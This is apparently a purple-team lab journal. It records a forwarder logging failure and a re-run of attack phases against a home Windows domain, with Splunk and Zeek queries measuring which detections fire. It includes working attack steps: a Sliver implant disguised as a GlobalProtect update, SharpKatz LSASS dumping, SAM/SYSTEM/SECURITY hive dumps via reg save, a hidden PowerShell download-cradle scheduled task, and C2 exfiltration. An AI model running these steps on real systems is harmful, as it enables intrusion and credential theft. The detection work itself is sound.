| eval clock=if(late=1 AND dropped=1,t_late-t_drop,null()), period=if(strftime(coalesce(t_late,t_drop),"%H:%M")<"17:25","1 before 17:25","2 after")
| stats sum(late) AS late, sum(dropped) AS dropped, min(lag) AS min_s, median(lag) AS med_s, max(lag) AS max_s, min(clock) AS clock_min, max(clock) AS clock_max BY period pair query
```

By day:

```spl
index=* sourcetype=zeek source="*conn.log" "192.168.182.135" earliest="11/01/2026:00:00:00" latest="12/22/2026:17:45:00"
| rex field=_raw "^[\d.]+\t\S+\t192\.168\.182\.135\t\d+\t\S+\t53\tudp\t(?:\S+\t){9}(?<op>\d+)\t\S+\t(?<rp>\d+)\t"
| where isnotnull(op)
| eval day=strftime(_time,"%Y-%m-%d"), late=if(tonumber(op)=0,1,0), none=if(tonumber(op)>0 AND tonumber(rp)=0,1,0), ok=if(tonumber(op)>0 AND tonumber(rp)>0,1,0)
| stats sum(ok) AS answered, sum(none) AS no_reply, sum(late) AS late BY day
| eval pct=round(100*no_reply/(answered+no_reply),1)
```

The five-minute table is the second extraction with the `duration` column added, grouped by
`tonumber(strftime(_time,"%M"))%5`. The table by guest captures the sender instead of fixing it, marks
each minute with the DC's unanswered count through `eventstats`, and splits at five.

The trigger, which an earlier search missed because it grouped by destination and the destination
rotates:

```spl
index=* sourcetype=zeek source="*conn.log" earliest="12/22/2026:16:50:00"
| rex field=_raw "^[\d.]+\t\S+\t(?<src>\S+)\t\d+\t(?<dst>\S+)\t(?<port>\d+)\t(?<proto>\w+)\t"
| where match(src,"^(fd15|fe80)") AND NOT match(dst,"^(ff0|fe80|fd15)")
| eval phase=_time%300, cycle=floor(_time/300)
| stats count, dc(cycle) AS cycles, dc(dst) AS addresses, min(phase) AS first, median(phase) AS middle, stdev(phase) AS spread, values(dst) AS examples BY src port proto
```

**One trap, because it gave a wrong answer first.** Taking the start of the reply's own flow as the
time of the query returns a lag near zero for every late reply, which reads as "the firewall drops
timely replies". `orig_pkts = 0` on all of those flows is what shows that Zeek saw no query in
them.

### The test

It changes nothing and doubles as a pre-flight check. A stall shows as a maximum near 12,000 ms. Eleven
minutes cover at least two cycles:

```powershell
& {
  $end = (Get-Date).AddMinutes(11); $rows = [ordered]@{}
  while ((Get-Date) -lt $end) {
    $min = [DateTime]::UtcNow.ToString("HH:mm")
    if (-not $rows.Contains($min)) { $rows[$min] = [pscustomobject]@{ UTC = $min; Lookups = 0; Slow = 0; MaxMs = 0 } }
    $ms = [int](Measure-Command { Resolve-DnsName "x$(Get-Random).google.com" -Server 8.8.8.8 -Type A -DnsOnly -ErrorAction SilentlyContinue | Out-Null }).TotalMilliseconds
    $rows[$min].Lookups++
    if ($ms -gt 1000) { $rows[$min].Slow++ }
    if ($ms -gt $rows[$min].MaxMs) { $rows[$min].MaxMs = $ms }
    Start-Sleep -Milliseconds 300
  }
  $rows.Values | Format-Table -AutoSize
}
```

## THEPUNISHER sent no Windows logs for eight hours, and seven alerts went unanswered - 22 Dec 2026

From its boot at about 16:50 on 22 December until 00:58:31 the next day, no Windows event log from
THEPUNISHER reached the index: no Security, System, Sysmon, PowerShell or Defender. Perfmon, the
firewall log and the file inputs of the same forwarder kept arriving, so the host looked healthy.
It is the only host in phases 9b and 10, the source in phase 11, and one of two in phases 8 and 12. A
step 9 run in that state would have recorded misses that say nothing about detection.

### The cause is a thirty-second limit at start

`splunkd.log` on the host, with the thread names left out:

```text
12-22-2026 16:52:40.712 +0100 ERROR ModularInputs - Introspecting scheme=WinEventLog: killing process, because executing it took too long (over 30000 msecs).
12-22-2026 16:52:41.259 +0100 ERROR ModularInputs - Unable to initialize modular input "WinEventLog" defined in the system context: Introspecting scheme=WinEventLog: script running failed (exited with code 255)..
```

When the forwarder starts, it runs the input once to learn what it accepts, and gives it thirty seconds.
On 15 December the Windows log input answered in 2.4 s. On 22 December it had not answered after thirty,
so the forwarder killed it, and it did not try again. Eight hours later `splunkd.exe` and
`splunk-perfmon.exe` were still running from the boot, and `splunk-winevtlog.exe` was not there. Why the
answer took so long that time was not measured.

**It is rare, and it is not the first time.** That log goes back to 24 March 2026 and records this check
92 times. It completed 90 times and was killed twice: 22 December, and **25 October at 00:25:39**.
The second falls inside the 67-minute outage that
[`config/README.md`](../config/README.md#what-the-redeployment-turned-up-on-the-way) describes as inputs
that had wedged. From that moment on they had not wedged, they had failed to start. Why the forwarder was
starting then, about seven minutes after the last Windows event it had delivered, was not traced.

### The repair recovers the eight hours, late

`Restart-Service SplunkForwarder` brought the input back. It reads each log on from where it had
stopped, so the eight hours were delivered after the fact: at 01:03 the index held 39,902 Windows events
since the boot, the oldest from 16:50:50, and Security and Sysmon were current to the minute. That count
was not compared with the host's own logs. The pack's scheduled detections look back 24 hours, so they
would still have seen those events, up to eight hours late.

### The rule found it, and nobody responded

`Purple - Telemetry Gap` was
[written after the October outage](../detections/README.md#the-pipeline-health-search-and-the-one-bug-found-by-reading),
for exactly this. It runs every fifteen minutes, and it returned a result in **every one of its 32 runs
from 17:00 to 00:45**. The run before those, at 16:45, came before the boot, and the one after them, at
01:00, came after the repair; neither had a result. With repeats inside an hour suppressed, that made
**seven alerts** in `_audit`: 17:00, 18:15, 19:15, 20:30, 21:45, 22:45 and 00:00. The records counted
here carry a count and not the host, but THEPUNISHER met the rule's condition at each of the 32 runs.

So the answer was there ten minutes after the boot. The check made at 17:18 did not ask for it. It asked
only for each host's newest **firewall** record, because that was the log that had failed a week
earlier, and from THEPUNISHER that one was still arriving. The host was taken as healthy for seven more
hours, and the silence was found from an absence, when its boot was missing from a list of `6005`.

**No finding of 22 December rests on the missing logs.** They use Zeek, the logs of HYDRA-DC and
SPIDERMAN, and the firewall logs, and the list of THEPUNISHER's clock corrections used that day ends on
15 December.

### What changes

The run gains a step and not a rule: after the reboot, [the pre-flight of step
9](README.md#build-sequence) now checks the Security and Sysmon channels of each host, and asks whether
the three pipeline rules have found anything. Starting the forwarder later, or restarting it some
minutes after boot, might make this rarer or shorter. Neither is applied before step 9, because it would
change the estate the run measures.

## Step 9 - hardened kill-chain re-run with steady internet (phases 8-12) - measured 25-26 Dec 2026

Step 9 is the third kill-chain run, phases 8-12 only, against the ~~fully hardened and patched~~ hardened
estate (corrected 28 December 2026: [the DC is years behind on
updates](#the-lever-that-works-is-the-policy-not-the-service)), with steady internet and IPv6 off (`ms_tcpip6` disabled on all three Windows hosts, carried
over from [the 22 December NAT fix](#the-dcs-dns-replies-arrive-late-and-the-nats-ipv6-is-the-reason---measured-22-dec-2026)).
It sits beside the before-run and step 7 as a third state rather than replacing either: the three
runs differ in internet condition and address family as well as in hardening, so this is recorded
as its own column, not a rewrite of step 7's.

**Pre-flight.** `preflight-step9-hardening.ps1` ran on all three hosts about an hour after a cold
boot: HYDRA-DC 26 pass / 2 CHECK, THEPUNISHER 22 pass / 1 CHECK, SPIDERMAN 21 pass / 1 CHECK. Full
detail is in [`infrastructure/hardening-baseline.md`](infrastructure/hardening-baseline.md#step-9-pre-flight-reading-25-december-2026).
Three controls had drifted since November - `Directory Service Access` auditing off on all three,
`LDAPServerIntegrity` back to `1` on the DC, LLMNR back on on both workstations - and none of the
three touch phases 8-12. ~~`DefaultDomainSupportedEncTypes` stays unresolved for the same reason it
was unresolved in November: the script reads the wrong registry path.~~ (Corrected 28 December 2026: the
script reads the right path, and [the value is in the wrong
one](#the-enforcement-was-a-preference-and-the-zero-was-client-behaviour).) None of this blocked the run.

**Defender signatures did not move during the run.** `Get-MpComputerStatus` on all three hosts
before the first foothold and again after phase 12 both read `1.467.168.0`
(`AntivirusSignatureVersion` and `AntispywareSignatureVersion` identical). Every result below is
against one unchanging signature set, not a set that updated mid-run.

**Foothold.** Fresh Sliver build, codename `FLEXIBLE_COACH`, `generate --mtls 192.168.182.133:443
--os windows --arch amd64 --format exe`, saved as `GlobalProtect_Update.exe`, SHA-256
`041aa8bb18efc3362bd5d4706947dec332ee26f3bff851373bd0106698c4044d`, 34,759,168 bytes. Served from
Kali's existing Apache (`chmod 644`, confirmed `curl` 200) and pulled with `Invoke-WebRequest` /
`Start-Process` as the ~~unprivileged~~ everyday account on each workstation - no elevation attempted, matching
step 7's privilege-gap measurement intent (corrected 28 December 2026: `frankcastle` is a local administrator). Defender did not react to delivery or execution on
either host.

- SPIDERMAN: session `f8895793`, `MARVEL\pparker`, Medium integrity, no `SeDebugPrivilege`, no
  `SeImpersonatePrivilege`. Step 7's SPIDERMAN foothold was `peterparker`; the account name differs
  and the integrity class and privilege set - what phase 8's measurement actually depends on - do
  not.
- THEPUNISHER: session `433fd484`, `frankcastle`, High integrity, `SeDebugPrivilege Enabled`. Same
  account as step 7's Phase 9b session.

**Scope note.** Step 7's own Phase 8 section is SPIDERMAN-and-THEPUNISHER at the foothold level;
its SPIDERMAN *continuation* (SplunkUniversalForwarder scripted-input privilege escalation to
SYSTEM, then a SAM dump via VSS) is a second attack chain grafted onto that section, not part of
the formal Phase 9b scope. Step 9 does not repeat that continuation - it measures phases 8-12 as
the phase register defines them, on both hosts for phase 8 and on THEPUNISHER only for 9b, matching
step 7's own dedicated Phase 9b section rather than its Phase 8 addendum.

### Phase 8 - LSASS Access (SharpKatz via execute-assembly), step 9

**SPIDERMAN.** `execute-assembly /var/www/html/SharpKatz.exe --Command logonpasswords` from
session `f8895793`. Output: the system-info banner followed by "Run in High integrity context" -
the same unreliable message step 7 already established is not a privilege indicator in this
environment. `getprivs` confirms the real state: Medium integrity, no `SeDebugPrivilege`, no
`SeImpersonatePrivilege`.

Escalation was attempted and failed, with one false start on the way: `migrate --pid 2776` was
tried first and "succeeded" instantly - and was wrong to try, because `2776` was the implant's own
PID from the preceding `getprivs`, making it a no-op self-migration rather than a privilege test.
Corrected by taking `services.exe`'s PID (`872`, a genuine SYSTEM-owned process) from `ps` and
migrating to that instead:

```
getsystem         -> [!] Access is denied.
migrate --pid 872 -> [!] Access is denied. (rpc FailedPrecondition)
```

```splunk
index=* EventCode=10 TargetImage="*lsass*" host="SPIDERMAN" earliest=-30m
| table _time, SourceImage, GrantedAccess
```

13 rows, all `MsMpEng.exe` or `svchost.exe`, none from the implant. SharpKatz never reached
`OpenProcess` on `lsass.exe` - the attack stopped at the privilege gap, identical mechanism to
step 7's SPIDERMAN result.

**THEPUNISHER.** Same command from session `433fd484`. Output: the system-info banner only, then
silent termination - no "High integrity" message, no credentials, no error. This is step 7's
"round 2" signature exactly: SharpKatz detects `RunAsPPL=1` at startup and self-aborts before
calling `OpenProcess`, even though `frankcastle` holds `SeDebugPrivilege` at High integrity.

```splunk
index=* EventCode=10 TargetImage="*lsass*" host="THEPUNISHER" earliest=-30m
| table _time, SourceImage, GrantedAccess
```

4 rows, all `svchost.exe`. Defender check (`EventCode IN (1116,1117)`, both hosts, same window):
0 rows - SharpKatz was not flagged on either host.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#10` LSASS Access (SPIDERMAN, no PPL) | foothold Medium integrity, no SeDebug; `getsystem`/`migrate` denied; EventCode=10 did not fire | same mechanism, different account (`pparker`); 13 benign EventCode=10 rows, none from the implant | M - ✗ silent, structural |
| `#10` LSASS Access (THEPUNISHER, RunAsPPL=1) | PPL causes SharpKatz to self-abort before `OpenProcess`; no EventCode=10; control erases telemetry | identical signature, same account (`frankcastle`); 4 benign rows, none from the implant | M - ⊘ blocked |
| Defender - SharpKatz detection (both hosts) | silent on all runs | silent | M |

**A separate `#10` firing in the step-9 window, unrelated to the attack.** The shipped rule - which does not yet carry the held `C:\Windows\Sysmon64.exe` exclusion - fired once at 18:20:03 on 25 December on a benign `Sysmon64.exe` read of `lsass.exe` on HYDRA-DC (`GrantedAccess 0x1fffff`, the handle opened at 18:09:27.338). That is in the pre-flight / reboot window, about six hours before the foothold landed (00:01 on 26 December), so it is not an attack-time event, and HYDRA-DC is outside the phase-8 host scope in any case. The same benign reader was recorded on 30 and 31 October in the before-run write-up, so this is a repeat of a known false positive rather than a new one, and it is the one the held Sysmon64 exclusion targets. Running the shipped `#10` verbatim over a window containing it returns that single row and nothing from the implant or any attack process.

### Phase 9b - SAM Hive Dump (THEPUNISHER, frankcastle), step 9

Same technique as step 7's dedicated Phase 9b: local admin at High integrity, RunAsPPL makes an
LSASS dump pointless so it was not attempted, and `reg save` proceeds directly without an
escalation step. Session `433fd484` (pre-crisis - see Phase 10 below for what happened to this
session immediately afterward), same `reg save HKLM\<hive> C:\Windows\Temp\<name>_tp.hive /y`
structure as the original run, three hives:

```
C:\Windows\Temp\sam_tp.hive
C:\Windows\Temp\system_tp.hive
C:\Windows\Temp\security_tp.hive
```

All three returned "The operation completed successfully." Defender did not block any of them.
Unlike the original Phase 9b, the hives were not downloaded or run through `impacket-secretsdump`
this time - step 7 already extracted and cracked the hashes behind these three hives, and step 9's
purpose is the rule coverage, not re-proving credential material that does not change between
runs.

Confirmation comes from Sysmon process-creation (`EventCode=1`). The Security `4688` events for these
three `reg.exe` launches exist and do carry their command line: the "include command line in process
creation events" audit setting is on across the estate (the step-9 pre-flight reads it `= 1` on all
three hosts), the Splunk Add-on for Windows exposes that field as `Process_Command_Line` rather than
`CommandLine`, and the scheduled `#7` rule - which keys on `4688` `Process_Command_Line` - in fact
fired on these three on the instance at 00:20:02. An earlier version of this cell filtered a
reconstructed `CommandLine="*reg save*"` and got nothing; that was the wrong field name, not a blank
channel (and `reg.exe`'s own line reads `reg  save` with a double space, so even the right field needs
care). Sysmon `EventCode=1` is used here regardless, because it carries the full command line and the
parent chain in one place:

```splunk
index=* EventCode=1 host="THEPUNISHER" Image="*reg.exe" earliest="12/26/2026:00:14:00" latest="12/26/2026:00:16:00"
| table _time, Image, CommandLine, ParentImage, ParentCommandLine
| sort _time
```

| `_time` | `CommandLine` | `ParentCommandLine` |
| ------- | ------------- | ------------------- |
| 00:14:50.288 | `reg  save HKLM\SAM C:\Windows\Temp\sam_tp.hive /y` | `cmd.exe /c "reg save HKLM\SAM C:\Windows\Temp\sam_tp.hive /y"` |
| 00:15:03.411 | `reg  save HKLM\SYSTEM C:\Windows\Temp\system_tp.hive /y` | `cmd.exe /c "reg save HKLM\SYSTEM C:\Windows\Temp\system_tp.hive /y"` |
| 00:15:11.826 | `reg  save HKLM\SECURITY C:\Windows\Temp\security_tp.hive /y` | `cmd.exe /c "reg save HKLM\SECURITY C:\Windows\Temp\security_tp.hive /y"` |

Three rows, one per hive, each `reg.exe` parented by `cmd.exe` and that `cmd.exe` parented in turn by
`C:\Temp\GlobalProtect_Update.exe` (confirmed separately in the `4688` process tree) - independent
confirmation the commands ran from the implant, not typed at a console. Which row is which hive is
read directly from the command line, not inferred from the order the operator typed.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#7` SAM Hive Dump (THEPUNISHER) | all three hives via `reg save`, Defender silent | same three hives, same command structure, Defender silent, confirmed independently in Sysmon `EventCode=1` | M - ✓ fires |
| `#10` LSASS Access (THEPUNISHER) | not attempted, RunAsPPL makes it pointless | same | M |

### Phase 10 - Scheduled Task Persistence (THEPUNISHER, frankcastle), step 9

**The registration survived a C2 outage it did not cause.** A `Register-ScheduledTask` one-liner
was sent through `execute -o powershell.exe` from session `433fd484` to build a task named
`\Updater`, running as SYSTEM, with a PowerShell download-cradle action. The console showed a long
spinner and no return; the operator pressed `Ctrl+Z`, which does not interrupt a single hung
command in this Sliver console - it suspends the entire `sliver-server` process, and both live
implant connections broke (`yamux: broken pipe`) at the same moment. Recovery was `exit` on the
accidentally-started second, empty `sliver-server` instance and `fg` on the original suspended one;
both implants reconnected on their own a few seconds later, as new sessions: THEPUNISHER `4d194f76`
(`frankcastle`), and SPIDERMAN produced two - `bfadcb59` and a duplicate, `c7d62ed5`, left over from
the Phase 8 self-migration mistake's second session. `bfadcb59` was used for everything after.

Whether the registration itself had already finished before the terminal appeared to hang, or
finished during the hang and before the suspend, is not separately known - what is known is that it
finished **before the connection broke**:

```splunk
index=* EventCode=4698 Account_Name!="*$" host="THEPUNISHER" earliest=-30m
| table _time, Task_Name, Account_Name
```

One row, `_time` `00:16:42.323` on 26 December - a good two minutes before the `yamux` errors at
roughly `00:18`-`00:19`. No repeat of the registration was needed.

The exact field values, taken by running `#9`'s own `rex`/`eval` pipeline from
[`../detections/splunk/purple_lab/default/savedsearches.conf`](../detections/splunk/purple_lab/default/savedsearches.conf)
verbatim against the raw `4698` rather than reading pre-extracted fields (the named fields
`task_command` / `task_args` / `task_runas` do not exist until that `rex` runs - an ad-hoc `table`
on the bare field names returns them blank, which looks like a miss and is not one):

```splunk
source="WinEventLog:Security" EventCode=4698 Account_Name!="*$"
| rex "<Command>(?<task_command>[^<]+)</Command>"
| rex "<Arguments>(?<task_args>[^<]+)</Arguments>"
| rex "<UserId>(?<task_runas>[^<]+)</UserId>"
| eval runas_system=if(task_runas=="S-1-5-18" OR upper(task_runas)=="SYSTEM" OR upper(task_runas)=="NT AUTHORITY\\SYSTEM",1,0)
| table _time host Account_Name Task_Name task_command task_args task_runas runas_system
```

| `_time` | Task_Name | task_command | task_args | task_runas | runas_system |
| ------- | --------- | ------------ | --------- | ---------- | ------------ |
| 00:16:42.323 | `\Updater` | `powershell.exe` | `-WindowStyle Hidden -c "IEX((New-Object Net.WebClient).DownloadString('http://192.168.182.133/update.ps1'))"` | `S-1-5-18` | `1` |

Both of `#9`'s trigger conditions - `runas_system=1` and the `DownloadString` match in `task_args` -
are satisfied by the same row. This is the matrix's standard for "fires": the shipped search text
run verbatim over the window that contains the attack, not a reading of alert history.

A second, accidental confirmation: a fresh THEPUNISHER session, `e65c8037`, appeared on its own well
after this phase, noticed only while selecting a session in the Sliver picker during phase 12. No
command asked for it. The likeliest explanation is `\Updater` completing a trigger cycle and
relaunching the implant - which, if true, is persistence actually working, observed as a side
effect rather than deliberately tested. It was left alone; neither of its two uses this run needed
it.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#9` Scheduled Task Persistence (THEPUNISHER) | fires, 1 of 1, `\WindowsDefenderScan` | fires, 1 of 1, `\Updater`; registration survived an unrelated C2 outage; a later unexplained-but-consistent session suggests the task also ran | M - ✓ fires |

### Phase 11 - SMB Exfil Attempt, step 9

**Three attempts to send the command, one real result.** `Copy-Item 'C:\Windows\Temp\sam_tp.hive'
'\\SPIDERMAN\BenignShare\sam_tp.hive'` from THEPUNISHER (`4d194f76`, post-reconnect), aimed at the
same local host firewall rule step 7 and [the 15 December
measurement](#phase-11---smb-exfil-attempt-blocked-by-a-local-host-firewall-rule---measured-4-dec-2026-mechanism-measured-15-dec-2026)
already found on SPIDERMAN.

1. `cmd.exe /c "copy ... \\SPIDERMAN\BenignShare\..."` with two backslashes typed before
   `SPIDERMAN`: Sliver's `execute -o` halves a doubled backslash inside a quoted string, so one
   landed on the target. Result: "The system cannot find the path specified" - a local-path error,
   not the expected network error, because the path itself was malformed before it ever reached the
   network stack. This is the same artifact step 7's Phase 11 section already documents; doubling to
   four backslashes is the fix there too.
2. The same command with four backslashes produced heavy console garbling on the operator's side
   (`Ctrl+U` did not fully clear it), with no clean read of the result. Abandoned rather than
   fought.
3. Switched to PowerShell's `Copy-Item` through `-EncodedCommand` (UTF-16LE base64, no backslashes
   or quotes in the argument at all, so none of Sliver's quoting behavior can touch it). First try,
   `execute -o powershell.exe -EncodedCommand <base64>`, failed before it ever reached the target:
   Sliver's own flag parser matched part of `-EncodedCommand` against one of its own short flags and
   returned `[*] Stderr saved at ncodedCommand`, exit status 1. Inserting `--` immediately after
   `powershell.exe` to mark "end of Sliver's own flags" fixed it:
   `execute -o powershell.exe -- -EncodedCommand <base64>`. This is a different failure mode from
   the backslash-halving above - not a quoting artifact inside an argument, but Sliver's parser
   consuming part of an argument it should have passed through untouched - and it is new to this
   matrix; nothing in the existing Phase 11 section names it.

The third attempt returned the genuine result:

```
Copy-Item : The network path was not found
```

**Zeek, and the same packet signature already on record.**

```splunk
index=* sourcetype=zeek source="*conn.log" dest_ip=192.168.182.138 dest_port=445 earliest=-10m
| table _time _raw
```

| `_time` | `orig_p` | `duration` | `orig_pkts` | `orig_ip_bytes` | `resp_pkts` | `conn_state` |
| ------- | -------- | ---------- | ----------- | --------------- | ----------- | ------------ |
| 00:29:53.863 | 50933 | 3.003991 | 3 | 156 | 0 | S0 |
| 00:30:00.880 | 50933 | - | 1 | 52 | 0 | S0 |
| 00:30:08.898 | 50933 | - | 1 | 52 | 0 | S0 |

One source port across all three rows - one connection attempt, not three. The gaps between SYNs
(within the first row and across the three) are 1, 2, 4, 8 seconds, and the packet split is
`3 + 1 + 1 = 5` - the exact shape [already established in the 15 December
measurement](#two-instruments-measured-15-december-agreeing-packet-for-packet): one attempt,
five retransmitted SYNs, Zeek's attempt-timeout splitting the sequence into three flow rows.
`resp_pkts = 0` on every row, same as before: nothing came back at all, not merely no SYN-ACK.

This run checked only Zeek - SPIDERMAN's `pfirewall.log` was not cross-referenced this time, so
this is a reproduction of Zeek's own signature, not a repeat of the two-instrument agreement. And
this run is IPv4-only by design (`ms_tcpip6` disabled estate-wide), so there is no IPv6 family to
test in parallel the way step 7 had; the absence of an IPv6 row here is the run's own scope, not a
finding.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| Local host firewall rule (`Block-THEPUNISHER-SMB`, inbound on SPIDERMAN) | blocks; "network path not found"; one attempt, five SYNs, `resp_pkts 0` | same block, same packet-level signature (3+1+1 packets, gaps 1/2/4/8, `resp_pkts 0`); IPv4 only, by this run's own scope; two new `execute -o` quoting artifacts surfaced and fixed along the way | M |
| `#15` Large Outbound Transfer | silent - correct | silent - correct; SMB blocked before data leaves THEPUNISHER | M |

### Phase 12 - C2 Exfil via Sliver MTLS Download, step 9

**First attempt, and a false negative caused by the test file, not by any control.** On THEPUNISHER
(`4d194f76`), `C:\Temp\exfil.bin` was meant to be a 15,000,000-byte stand-in for exfiltrated data,
built with `fsutil file createnew`. The first try, typed as a bare unquoted argument after
`execute -o powershell.exe --`, lost every backslash in the path (not merely a doubled pair -
`C:\Temp\exfil.bin` arrived as `C:Tempexfil.bin`, which PowerShell resolved as a drive-relative path
and created the file inside `frankcastle`'s home folder instead). Corrected with a single
`-EncodedCommand` that cleaned up the misplaced file and created the correct one in one shot - no
backslash survives base64 encoding, so this class of mangling cannot reach it. Result: `File
C:\Temp\exfil.bin is created`, in the right place this time.

`download "C:\Temp\exfil.bin"` (quoted - the native `download` command has the same unquoted-argument
problem as `execute -o`, a separate instance of it rather than the same bug reappearing) returned
`Wrote 15000000 bytes (1 file successfully, 0 files unsuccessfully) to /home/kali/exfil.bin`.

Measuring `#15` needs a completed connection, because [Zeek writes the final `conn.log` entry only
at connection teardown](#phase-12---c2-exfil-via-sliver-mtls-download---measured-4-dec-2026), a fact
step 7's own Phase 12 section already states. This run adds a mechanical detail to it: Sliver's
`kill` command removed the session from `sessions` (confirmed: THEPUNISHER no longer listed), but
did **not** close the underlying socket - `ss -tn | grep 182.137` on Kali still showed `ESTAB` on
port `50905` afterward. Closing it took a direct, surgical kill from the Kali side:
`sudo ss -K dst 192.168.182.137 dport 50905`, which worked and immediately produced a finished row.

```
orig_h=192.168.182.137  orig_p=50905  resp_p=443  duration=1512.670318s
orig_bytes=33953  resp_bytes=11615  conn_state=RSTR  missed_bytes=0
orig_pkts=445  orig_ip_bytes=51884
```

33,953 bytes for a connection that was supposed to carry a 15 MB file. `missed_bytes=0` rules out a
Zeek capture gap, and `orig_pkts=445` / `orig_ip_bytes=51884` rule out a bookkeeping error: the wire
genuinely carried about 50 KB, not 15 MB that Zeek mistallied. `fsutil file createnew` allocates a
sparse, all-zero file - it does not write real content - and Sliver, like most C2 frameworks,
compresses data in transit. An all-zero 15 MB payload compresses to a few tens of kilobytes, which
is exactly what crossed the wire. Sliver's client-side "Wrote 15000000 bytes" message reports the
size on disk at Kali **after decompression**, so it is consistent with this explanation, not
evidence against it. **This is a test-methodology finding, not a control or a tooling gap**: the
emptiness of the test file defeated a volume-based rule regardless of any host or network control,
and it would defeat it against an unhardened estate exactly the same way.

**Second attempt, with real entropy, on SPIDERMAN (`bfadcb59`) because THEPUNISHER's implant was
already spent proving the first point.** Built with a single `-EncodedCommand`:

```powershell
$b=New-Object byte[](15000000); (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes('C:\Temp\exfil2.bin',$b)
```

`WriteAllBytes` returns nothing, so success was confirmed separately before downloading -
`(Get-Item 'C:\Temp\exfil2.bin').Length` returned `15000000` - a check the first attempt skipped,
which is part of why its false negative was not caught sooner. `download "C:\Temp\exfil2.bin"`
returned `Wrote 15000000 bytes (1 file successfully, 0 files unsuccessfully) to
/home/kali/exfil2.bin`. `kill` on `bfadcb59` removed the session from `sessions` as before, but this
time `ss -tn | grep 182.138` was already empty before any forced close was attempted - unlike
THEPUNISHER's socket, this one had already torn down cleanly on its own. The two trials disagree on
how promptly `kill` closes the underlying socket; this is recorded as observed, not explained.

```
orig_h=192.168.182.138  orig_p=50966  resp_p=443  duration=1992.000540s
orig_bytes=15037551  resp_bytes=11432  conn_state=SF  missed_bytes=0
orig_pkts=11408  orig_ip_bytes=15497139
```

15,037,551 bytes against a 15,000,000-byte file - 0.25% overhead across the whole half-hour session,
essentially a 1:1 match. Genuine entropy does not compress away.

```spl
index=* sourcetype=zeek source="*conn.log" src_ip=192.168.182.138 dest_ip=192.168.182.133 dest_port=443 earliest="12/26/2026:00:00:00" latest=now
| rex field=_raw "^(?P<ts>\S+)\t\S+\t\S+\t\S+\t\S+\t\S+\t\S+\t\S+\t\S+\t(?P<orig_bytes>\S+)"
| bucket _time span=10m
| stats sum(orig_bytes) as bytes_out by _time
| eval mb_out=round(bytes_out/1024/1024,2)
```

| `_time` | `mb_out` |
| ------- | -------- |
| 00:00 | 0.03 |
| 00:10 | **14.35** |

Zeek's `_time` for a `conn.log` row is the connection's **start**, not its end, so the whole 15 MB
lands in the one bucket that contains `00:17:52` - the session's start time - regardless of how long
the connection stayed open afterward. 14.35 MB clears the 10 MB placeholder threshold with a 4.35 MB
margin. `#15` fires.

**What this does and does not reproduce from step 7.** Step 7 measured THEPUNISHER sustaining 25 of
25 ten-minute buckets above threshold over hours of an undisturbed beacon. Step 9's confirmed
measurement is one bucket, on SPIDERMAN, taken by deliberately forcing a connection closed early
enough to get a reading at all - the methodology that makes a measurement possible this run also
caps the window it measures. That the rule fires on real high-volume C2 traffic post-hardening is
confirmed; that it would sustain the same 25-of-25 pattern here was not separately tested, and the
host it fired on is not the host step 7's version fired on. `#15`'s own logic is host-agnostic, so
the substitution is treated as valid for the question step 9 is asking.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#15` Large Outbound Transfer | fires continuously, 25 of 25 buckets, THEPUNISHER | fires, one bucket at 14.35 MB, SPIDERMAN; first attempt (THEPUNISHER, all-zero test file) was a false negative from test methodology, caught and corrected before drawing a conclusion | M - ✓ fires |

> **Added 28 December 2026.** The search above is narrowed to SPIDERMAN and the C2 address. The shipped `#15`, run over the
> same night, returns one row more: THEPUNISHER at 00:00, 12.5 MB to `20.209.11.97`. That is
> [Defender uploading this run's implant](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft), and not the exfiltration.

### Limits of this run

- **Wazuh and Suricata were not independently re-checked.** Step 7 had a full four-layer breakdown
  for phases 8-12; step 9 measured Splunk/Sysmon/WinEventLog and Zeek only. Whether the Wazuh rules
  that fired on step 7's SPIDERMAN escalation chain would fire here too is unmeasured, and moot for
  the escalation chain specifically since step 9 did not run it (see the scope note above). Two rules
  were read [on 26 December](#wazuh-in-step-9-two-rules).
- **Phase 10's exact `Register-ScheduledTask` command text is not reproduced here.** Step 7's
  version shows the literal PowerShell; step 9's equivalent command was sent during the `Ctrl+Z`
  incident and was never cleanly echoed back before the console broke. What is measured - the
  resulting `4698` event and its `rex`-extracted fields - stands on its own regardless.
- **Phase 9b's hashes were not re-extracted or re-cracked.** Step 7 already did this; re-running it
  would answer a question step 9 was not asking.
- **The `#15` measurement is one bucket, not a sustained run**, for the reason given above.
- **The new THEPUNISHER session `e65c8037`** is noted and was not investigated further - it was not
  needed for anything this run still had to measure, and chasing it would have meant running a sixth,
  unplanned phase.

### Step 9 verdict - parity with step 7

Every phase that step 9 was scoped to measure - 8, 9b, 10, 11, 12 - reproduced the same result
step 7 recorded for it, once the one test-methodology error in phase 12's first attempt was caught
and corrected. Two new
Sliver `execute -o` / `download` quoting artifacts surfaced along the way (unquoted bareword
arguments losing every backslash rather than halving a doubled pair; `-EncodedCommand` being
partially consumed by Sliver's own flag parser without a `--` separator) and are recorded here for
the first time, alongside the already-known doubled-backslash artifact reproducing exactly as
before. No control regressed and no control newly failed between step 7 and step 9; the estate's
hardening holds under steady, IPv4-only internet the same way it held without it.

## Read-only pass over the index and the hosts, 26 December 2026

Read from the running instance, the sensor and the three Windows hosts on the evening of 26 December,
after the rules were deployed. Nothing was changed. The pass was meant to close open questions, and it
closed several of them by showing that a sentence already in this file was wrong. Each part says what it
corrects; the old wording stays where it was, with a note beside it. Column labels are translated, and where
one answer took several queries the block shows a single one that covers it.

**"60 days" below means 27 October to 26 December, and the lab was on for 21 of those days**, about 132 hours
in all. Every false-positive count here is priced on that and on two users, not on two months of a working
estate.

**The data is still there to read.** `main` holds 2,663 MB of its 30,000 MB cap (8.9%), so nothing is
being deleted, and 6 November from 11:00 to 17:10 still holds 54,332 Zeek, 59,600 Suricata and 32,807
Wazuh events. The before cells below come from that data and not from another run.

### The before column's other three layers, phases 5 to 10

```
index=main (sourcetype=wazuh OR (sourcetype=suricata event_type=alert))
    earliest="11/06/2026:12:00:00" latest="11/06/2026:17:25:00" NOT rule.id IN (60602,67027,60106,60137)
